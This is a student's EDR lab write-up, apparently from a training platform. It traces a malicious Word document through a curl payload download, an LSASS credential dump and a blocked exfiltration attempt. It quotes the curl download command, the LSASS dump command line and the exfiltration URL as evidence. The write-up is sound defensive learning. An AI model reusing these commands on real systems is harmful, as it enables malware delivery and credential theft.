# EDR Practical: Investigating Detections

## Objective

Use the EDR console to investigate recent detections. Identify the process chain, the downloaded payload, the credential-dumping tool and the exfiltration attempt.

## Tools Used

- EDR console (endpoint security dashboard, process info and IOC/indicators views)

## What I Did

1. Opened the EDR dashboard and reviewed the recent detections.
2. Opened the high-severity detection on DESKTOP-HR01 and followed the process chain.
3. Checked the `curl.exe` process details to find the download command and payload path.
4. Opened the credential-dumping detection on WIN-ENG-LAPTOP03 and checked `syncsvc.exe`.
5. Checked the network activity to find the exfiltration URL.
6. Reviewed the `UpdateAgent.exe` process to check whether it was malicious.

## Findings

The dashboard showed 53 active hosts and 4 new detections. Detection sources were anomaly, behaviour and threat intel. The recent detections were:

| Severity | Detection | Host |
| --- | --- | --- |
| High | Initial Access via Malicious Office Document | DESKTOP-HR01 |
| High | Credential Dumping via LSASS Memory Access | WIN-ENG-LAPTOP03 |
| Medium | Execution from AppData Directory | DESKTOP-DEV01 |
| Medium | Suspicious Persistence via Scheduled Task | DESKTOP-UATSERVER |

![](../../../cyber-security-101/assets/Pasted%20image%2020260826214509.png)
*Figure: EDR dashboard with 53 active hosts, 4 new detections and the recent detections list.*

On DESKTOP-HR01, the process chain was `WINWORD.EXE` → `CMD.EXE` → `CURL.EXE` → `INSTALL.EXE`. This shows a Word document leading to a command prompt, which ran curl to download a payload.

![](../../../cyber-security-101/assets/Pasted%20image%2020260826214053.png)
*Figure: Process chain WINWORD.EXE to CMD.EXE to CURL.EXE to INSTALL.EXE, with curl process details.*

`cmd.exe` ran `curl.exe` to download the payload. The command line was `curl http://ayebd.thm/payload.exe -o C:\Users\Public\install.exe`. So the absolute path of the downloaded malware on DESKTOP-HR01 was `C:\Users\Public\install.exe`. The parent process was `CMD.EXE`, the behaviour was "Downloaded external binary to disk", and the network activity showed the domain `ayebd.thm` on port 80.

![](../../../cyber-security-101/assets/Pasted%20image%2020260826214411.png)
*Figure: curl.exe details showing the download command and the payload path C:\Users\Public\install.exe.*

On WIN-ENG-LAPTOP03, the detection was credential dumping via LSASS memory access. The process chain was `explorer.exe` → `syncsvc.exe` → `lsass.exe`. The absolute path of the suspicious `syncsvc.exe` was `C:\Users\haris.khan\AppData\Local\Temp\syncsvc.exe`. Its command line was `syncsvc.exe -ma lsass.exe C:\Users\Public\dump_2025.dmp`. It accessed the memory of `lsass.exe` and wrote a dump to disk. The user was `haris.khan` and the file was not signed.

![](../../../cyber-security-101/assets/Pasted%20image%2020260826214628.png)
*Figure: Credential dumping detection. syncsvc.exe in the Temp folder accessed LSASS memory and wrote dump_2025.dmp.*

The exfiltration attempt on WIN-ENG-LAPTOP03 tried to send the dump to `https://files-wetransfer.com/upload/session/ab12cd34ef56/dump_2025.dmp`. The domain was `files-wetransfer.com`, port 80, and the status was "Blocked by EDR". Threat intel matched a known credential-dumping tool and mapped it to ATT&CK ID T1003.001.

![](../../../cyber-security-101/assets/Pasted%20image%2020260826214746.png)
*Figure: Blocked exfiltration attempt to files-wetransfer.com, mapped to ATT&CK T1003.001.*

I also reviewed `UpdateAgent.exe` running from `C:\Users\daniel.richards\AppData\Roaming\UpdateAgent.exe`. It made an outbound HTTP connection to 10.10.20.5 on port 8080. Threat intel marked it as a "Known internal IT utility tool", which points to legitimate activity rather than an attack.

![](../../../cyber-security-101/assets/Pasted%20image%2020260826230139.png)
*Figure: UpdateAgent.exe process details. Threat intel identifies it as a known internal IT utility tool.*

## What I Learned

- The process chain shows how an attack started and what it spawned next.
- Parent-child relationships, such as Word spawning CMD, are strong signs of malicious activity.
- Command line, file path, user, signature status and network activity together confirm the verdict.
- Not every AppData process is malicious. Threat intel context helps separate attacks from legitimate tools.

## Conclusion

The EDR console made the full attack visible: a malicious Office document downloaded a payload with curl on DESKTOP-HR01, and `syncsvc.exe` dumped LSASS credentials on WIN-ENG-LAPTOP03 and tried to exfiltrate the dump, which EDR blocked. The `UpdateAgent.exe` activity was a known internal tool.
